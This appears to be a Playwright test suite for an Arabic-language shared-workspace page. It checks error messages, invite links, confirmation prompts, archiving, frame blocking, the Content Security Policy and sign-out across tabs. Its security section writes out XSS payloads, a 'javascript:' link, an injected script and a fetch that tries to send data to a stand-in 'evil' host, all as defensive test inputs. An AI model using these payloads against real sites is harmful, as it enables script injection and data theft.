# The shared-space page: what it says when something is wrong, asking before something is lost, and staying safe on an address it shares
# with the notebook: hostile text never runs, the policy is closed, the notebook's storage is not touched, signing out closes every tab.
import json, os, re
from playwright.sync_api import sync_playwright
from space_mock import Pair, PW, SITE, btn, day, go, person, row, sees, tab, toast, until
fails = []
def ok(c, m): print(("PASS " if c else "FAIL ") + m); c or fails.append(m)
HTML = open(os.environ.get("SPACE_HTML", "../build/space_full.html"), encoding="utf8").read()
XSS = '<img src=x onerror="window.pwned=1">'

with sync_playwright() as p:
    chrome = p.chromium.launch(); w = Pair(chrome, HTML); sb, db = w.sb, w.db; c1 = w.client("عميل أول"); a = w.open()

    add = lambda t: (a.fill("#f-video [name=title]", t), btn(a, "ضيف", "#f-video").click())
    save = lambda pg: btn(pg, "احفظ الاتفاق").click()

    # ----- what the banner says, and when it goes
    a.goto(SITE + "#/c/" + c1); a.reload(); a.wait_for_selector("#deal"); sb.fail["space_state"] = 500; ok(sees(a, "المشكلة من عندنا") and "النت" not in a.inner_text("#off"), "a server error is not blamed on the internet"); sb.fail.clear(); ok(until(a, "!document.getElementById('off')", timeout=20000), "and the banner goes")
    sb.fail["space_item_save"] = "drop"; add("بعد انقطاع"); a.wait_for_selector("#off"); ok(until(a, "!document.getElementById('off')"), "one lost answer does not leave «مش متصل» on the page")

    # ----- an invite opened while the internet is down
    link = SITE + "#i=" + w.token(); h = person(chrome, sb, HTML); sb.offline = True; h.goto(link); sees(h, "مش عارفين نفتح المساحة"); sb.offline = False; btn(h, "جرّب تاني").click()
    ok(sees(h, "نور بيدعوك لمساحة"), "«جرّب تاني» still has the invite"); h.context.close()
    # ----- a link made in one tab and replaced in another
    go(a, "#/", "#tabs"); btn(a, "الأعضاء واللينك").click(); btn(a, "اعمل لينك جديد").click(); a.wait_for_selector("#link"); db.rpc(w.nour, "space_invite_create", p_space=w.sp); ok(until(a, "!document.getElementById('link')"), "a link that was replaced elsewhere is no longer offered to copy")

    # ----- taking back an old delivery, and an agreement that starts later
    c5 = w.client("عميل قديم"); d1 = w.deal(c5); v = w.video(c5, "فيديو قديم"); w.move(v, "todo", "delivered"); db.admin(f"update public.space_items set done_on='{day(-1)}' where id='{v}'"); w.deal(c5, start=0, end=30, p_replaces=d1); go(a, "#/c/" + c5); btn(a, "خلص", "#work", False).click()
    row(a, "فيديو قديم").get_by_role("button", name="رجّعها", exact=False).click(); a.wait_for_timeout(500)
    frozen = lambda: db.admin(f"select stage from public.space_items where id='{v}'")["rows"][0]["stage"]
    ok(frozen() == "delivered" and "الاتفاق الجديد" in a.inner_text("#done") and a.evaluate("document.activeElement.innerText") == "لأ", "taking back a video from an old agreement asks first, with the keyboard on «لأ»")
    if btn(a, "لأ").count(): btn(a, "لأ").click(); ok(a.evaluate("document.activeElement.dataset.do") == "ask", "«لأ» puts the keyboard back where it was"); btn(a, "رجّعها", exact=False).first.click(); btn(a, "أيوه، رجّعها").click()
    ok(toast(a, "رجعت للمفتوح") and frozen() == "todo", "and «أيوه» takes it back")
    btn(a, "المفتوح", "#work", False).click(); btn(a, "اتفاق جديد").click(); a.fill("[name=count]", "9"); a.fill("[name=starts]", day(5)); a.fill("[name=ends]", day(40)); save(a); a.wait_for_timeout(500)
    ok("مش هيتحسب" in a.inner_text("#deal") and w.current(c5)["count"] == 3, "a new agreement that leaves days between the two says what happens to them first")
    if a.locator("[name=count]").count(): save(a)
    ok(until(a, "!document.querySelector('[name=count]')") and w.current(c5)["count"] == 9, "and is saved on the second press")

    # ----- the renewal is written days late: what was delivered since it began counts on it
    c6 = w.client("عميل الشهر"); d6 = w.deal(c6, start=-35, end=-5); v6 = w.video(c6, "فيديو بعد الشهر"); w.move(v6, "todo", "delivered"); go(a, "#/c/" + c6); btn(a, "اتفاق جديد").click()
    ok("من يومها بيتحسب على الجديد" in a.inner_text("#deal"), "the form says which deliveries the new agreement takes")
    a.fill("[name=count]", "4"); a.fill("[name=starts]", day(-4)); a.fill("[name=ends]", day(26)); save(a)
    ok(until(a, "!document.querySelector('[name=count]')&&[...document.querySelectorAll('#deal .nums dd')].map(e=>e.innerText).join()==='1,3'"), "a late renewal counts the video delivered since its first day")

    # ----- the «رجوع» line leaves in the end, even when the keyboard is on it
    go(a, "#/c/" + c5); v = w.video(c5, "فيديو سريع"); row(a, "فيديو سريع").get_by_role("button", name="اتسلم", exact=False).click(); toast(a, "اتسلم"); a.clock.fast_forward(16000); ok(a.locator("#toast button").count() == 1, "«رجوع» waits while the keyboard is on it")
    for _ in range(4): a.clock.fast_forward(16000); a.wait_for_timeout(50)
    ok(a.locator("#toast button").count() == 0, "but not for ever")

    # ----- archiving a video and a client, and bringing each back
    v = w.video(c1, "للأرشيف"); go(a, "#/c/" + c1); row(a, "للأرشيف").locator(".ttl").click(); btn(a, "أرشفها").click(); ok(toast(a, "اتأرشفت") and row(a, "للأرشيف").count() == 0, "a video goes to the archive"); btn(a, "رجوع").click(); row(a, "للأرشيف").wait_for(); ok(True, "and «رجوع» brings it")
    btn(a, "عدّل العميل").click(); btn(a, "أرشف العميل").click(); ok("رجوع" in a.inner_text("#top"), "archiving a client asks, and says how to bring it back"); a.keyboard.press("Escape"); ok(btn(a, "أيوه، أرشفه").count() == 0 and a.evaluate("document.activeElement.dataset.do") == "ask", "Escape is «لأ»")
    btn(a, "أرشف العميل").click(); btn(a, "أيوه، أرشفه").click(); a.wait_for_selector("#clients"); ok(until(a, "!document.getElementById('clients').innerText.includes('عميل أول')"), "it leaves the list"); btn(a, "رجوع").click(); ok(sees(a, "عميل أول"), "and comes back")
    # ----- the invite link: copy, cancel
    if not a.locator("#panel").count(): btn(a, "الأعضاء واللينك").click()
    btn(a, "اعمل لينك جديد").click(); a.wait_for_selector("#link"); url = a.input_value("#link"); a.context.grant_permissions(["clipboard-read", "clipboard-write"]); btn(a, "انسخ اللينك").click(); ok(toast(a, "اللينك اتنسخ") and a.evaluate("navigator.clipboard.readText()") == url, "the link is copied")
    btn(a, "الغي اللينك").click(); ok(toast(a, "اتلغى") and a.locator("#link").count() == 0 and db.rpc(None, "space_invite_peek", p_token=url.split("#i=")[1]) is None, "and cancelled")
    # ----- never inside another page
    f = tab(a.context); f.goto(SITE); f.evaluate("()=>{}"); f.context.route("https://frame.example.test/", lambda r: r.fulfill(status=200, content_type="text/html", body=f'<iframe src="{SITE}"></iframe>')); f.goto("https://frame.example.test/"); f.wait_for_timeout(700)
    ok("افتح الصفحة لوحدها" in f.frames[1].inner_text("#app"), "inside a frame it shows nothing"); f.close()

    # ----- text and links from the other person never run, and the notebook's keys on the same address are never touched
    c6 = w.client("عميل " + XSS); dx = w.deal(c6, w.tarek, p_terms=XSS, p_link="https://example.com/ok"); w.video(c6, "فيديو " + XSS, [w.him], w.tarek)
    db.admin(f"alter table public.space_deals drop constraint if exists space_deals_link_check; update public.space_deals set link='javascript:window.pwned=1' where id='{dx}'; update public.space_members set name='{XSS[:40]}' where id='{w.him}'; update public.spaces set name='{XSS}', rev=rev+1 where id='{w.sp}'")
    KEYS = {"gh-cfg": '{"token":"SYNTHETIC-NOTEBOOK-KEY"}', "gh-cache": "{}", "daftar-beta-session": '{"access_token":"SYNTHETIC-BETA-KEY"}', "beta:docs": "[]"}
    spy = "if(!localStorage.getItem('gh-cfg'))for(const [k,v] of Object.entries(" + json.dumps(KEYS) + "))localStorage.setItem(k,v);window.touched=[];for(const m of ['getItem','setItem','removeItem','clear','key']){const o=Storage.prototype[m];Storage.prototype[m]=function(k,...r){window.touched.push(k===undefined?m:k);return o.call(this,k,...r)}}"
    x = w.open(at="#/c/" + c6, init=spy)
    for h, sel in [("#/c/" + c6, "#deal"), ("#/", "#clients"), ("#/mine", "#mine")]:
        go(x, h, sel); sees(x, "<img"); ok(x.locator("#app img").count() == 0 and x.locator("a[href^='javascript' i]").count() == 0 and x.evaluate("window.pwned") is None, f"a hostile name, title, terms and link are text on {sel}")
    btn(x, "الأعضاء واللينك").click(); ok(XSS[:40] in x.inner_text("#panel") and x.locator("#app img").count() == 0, "and in the members list")
    x.evaluate("""()=>{const d=document.createElement('div');d.innerHTML='<img src="x" onerror="window.pwned=2"><a id=evil href="javascript:window.pwned=3">x</a>';document.body.append(d);document.getElementById('evil').click();const s=document.createElement('script');s.textContent='window.pwned=4';document.body.append(s)}"""); x.wait_for_timeout(400)
    ok(x.evaluate("window.pwned") is None, "even if a tag got in, the policy stops its handler, its link and its script")
    ok(x.evaluate("async()=>{try{await fetch('https://evil.example.test/?k=1',{mode:'no-cors'});return 'sent'}catch(_){return 'stopped'}}") == "stopped" and not any("evil" in u for u in x.asked if u.startswith("https://evil")), "nor can anything be sent to another address")
    touched = set(x.evaluate("window.touched")); left = x.evaluate("ks=>ks.map(k=>localStorage[k])", list(KEYS))
    ok(touched <= {"daftar-space-session", "daftar-space-last"} and left == list(KEYS.values()), f"the notebook's and the beta's storage is neither read nor changed {sorted(touched)}")
    btn(x, "اخرج من الحساب").click(); x.wait_for_selector("#f-login"); ok(x.evaluate("ks=>ks.map(k=>localStorage[k])", list(KEYS)) == list(KEYS.values()), "signing out leaves them too"); x.context.close()
    csp = dict(d.strip().split(" ", 1) for d in re.search(r'Content-Security-Policy" content="([^"]+)"', HTML)[1].split(";"))
    ok(csp == {"default-src": "'none'", "script-src": csp["script-src"], "style-src": csp["style-src"], "font-src": "data:", "img-src": "data:", "connect-src": "https://example-project.supabase.co", "base-uri": "'none'", "form-action": "'none'"}, "the policy has these rules and no other")
    ok(all(re.fullmatch(r"'sha256-[A-Za-z0-9+/]{43}='", csp[k]) for k in ("script-src", "style-src")), "one script and one style, by hash only")

    # ----- signing out in one tab; closing the space
    go(a, "#/c/" + c1); a2 = tab(a.context); a2.goto(SITE); a2.wait_for_selector("#tabs"); btn(a2, "الأعضاء واللينك").click(); btn(a2, "اخرج من الحساب").click(); ok(sees(a, "معندكش حساب؟") and "عميل أول" not in a.inner_html("#app"), "signing out in one tab closes the other")
    w.login(a); a.wait_for_selector("#tabs, #deal"); go(a, "#/", "#tabs"); btn(a, "الأعضاء واللينك").click(); btn(a, "امسح المساحة").click(); btn(a, "أيوه، امسحها").click()
    ok(sees(a, "المساحة اتقفلت") and "شالك" not in a.inner_text("#app"), "who closes the space is told it is closed, not that someone removed them")
    ok(all(pg.errs == [] for pg in (a,)), "no script errors")
    chrome.close(); sb.db.close()
print(len(fails), "failures")
